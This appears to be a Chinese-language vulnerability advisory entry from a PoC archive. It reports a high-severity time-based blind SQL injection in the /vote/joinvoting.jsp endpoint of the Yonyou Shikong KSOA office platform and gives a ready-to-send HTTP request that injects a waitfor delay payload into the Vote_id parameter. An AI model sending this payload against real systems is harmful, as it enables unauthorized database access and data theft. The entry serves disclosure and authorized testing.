---
title: 用友时空KSOA /vote/joinvoting.jsp SQL 注入漏洞
cve: ''
severity: 高危
type: SQL注入,盲注
vendor: 用友
product: ''
published: '2026-09-29'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/DHMi-S9mv2PCBgq_0tzePHzByeu1x6RON1nECUhNheFCau4dlZ_A28iBpMpRzII30Xd9FG7OGWw5uzGRDm0p2hkdn0v8tBdFAbxNEoKffg
references:
- https://gobysec.net/updates#
---

# 用友时空KSOA /vote/joinvoting.jsp SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DHMi-S9mv2PCBgq_0tzePHzByeu1x6RON1nECUhNheFCau4dlZ_A28iBpMpRzII30Xd9FG7OGWw5uzGRDm0p2hkdn0v8tBdFAbxNEoKffg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入,盲注
- **收录日期**：2026-09-29
- **PoC 状态**：Public

## 描述

用友时空KSOA是用友网络科技股份有限公司推出的协同办公与企业管理平台，面向企业组织提供知识管理、流程协作、投票调查、论坛交流、通讯录等办公自动化能力，帮助企业实现信息共享和业务协同。用友时空KSOA /vote/joinvoting.jsp 接口存在SQL注入漏洞，攻击者可获取数据库敏感信息。

## PoC

```http
GET /vote/joinvoting.jsp?Vote_id=%27;waitfor+delay+%270:0:0%27--+&isModel=&isClose= HTTP/1.1
Host:
```

独立文件：[`pocs/2026/2026_用友时空ksoa-vote-joinvoting-jsp-sql-注入漏洞.http`](../../pocs/2026/2026_用友时空ksoa-vote-joinvoting-jsp-sql-注入漏洞.http)


## 参考链接

- https://gobysec.net/updates#
